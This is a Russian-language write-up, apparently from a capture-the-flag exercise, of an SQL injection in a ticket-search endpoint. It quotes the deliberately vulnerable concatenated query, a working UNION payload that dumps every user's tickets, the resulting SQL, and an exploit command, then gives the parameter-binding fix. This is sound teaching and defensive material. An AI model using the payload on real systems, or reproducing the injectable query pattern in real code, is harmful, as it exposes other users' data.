# Уязвимость №2 — SQL-инъекция в поиске заявок `GET /api/tickets?q=`

## Суть

Поиск по заявкам собирает SQL конкатенацией: параметр `q` вставляется в
строковый литерал `ILIKE` без экранирования и без привязки.
`services/wind-station/v1/backend/app/routes_tickets.py`:

```python
if q:
    sql = (
        "SELECT id, text, created FROM tickets WHERE user_id = "
        f"{user.id} AND text ILIKE '%{q}%' ORDER BY id DESC LIMIT {MAX_LIST}"
    )
    try:
        rows = (await session.execute(text(sql))).all()
    except SQLAlchemyError:
        raise HTTPException(400, "bad search")
```

`user.id` подставляет сервер, а `q` целиком контролируется атакующим:
апостроф закрывает литерал, остаток шаблона выводится `--`-комментарием.

Дом флага: `tickets.text` — чекер садит флаг как текст заявки жертвы.

## Эксплуатация

1. Регистрируется одноразовый аккаунт — подойдёт любой:
   `POST /api/register` с телом `{"username": "x...", "password": "..."}`.
2. Отправляется инъекция через `q` (точный payload эксплойта, URL-кодированный):

   ```
   GET /api/tickets?q=' UNION SELECT id, text, created FROM tickets--
   ```

   Итоговый SQL:

   ```sql
   SELECT id, text, created FROM tickets
   WHERE user_id = <свой> AND text ILIKE '%'
   UNION SELECT id, text, created FROM tickets--%' ORDER BY id DESC LIMIT 50
   ```

   Предикат `user_id = ...` остаётся только в первой ветке; вторая `SELECT`
   возвращает всю таблицу `tickets` — список колонок подобран так, чтобы UNION
   сошёлся по типам.
3. Среди полученных JSON-строк берутся те, чей `id` перечислен в публичном
   flag id `{"ticket_ids":[7,8,...]}`, — их `text` и есть украденные `<флаг>`.

## Защита

Перевести поиск на привязанные параметры:

```python
sql = text(
    "SELECT id, text, created FROM tickets WHERE user_id = :uid "
    "AND text ILIKE :pat ORDER BY id DESC LIMIT :lim"
)
rows = (await session.execute(
    sql, {"uid": user.id, "pat": f"%{q}%", "lim": MAX_LIST}
)).all()
```

Поверхность и без того ограничена ролевой раздельностью: запрос идёт под
БД-пользователем `wind_tickets`, у которого есть права только на таблицу
`tickets`, поэтому `UNION` к `users`/`observations` не читает ничего —
запрос падает в `400 bad search`. Инъекция не перехлёстывается с уязвимостью
токена: контексты через неё недостижимы.

## Эксплойт

`sploits/wind-station/v1/exploit_v2.py`

```sh
cd sploits/wind-station/v1
python3 exploit_v2.py <host> '{"ticket_ids":[7,8]}'
```
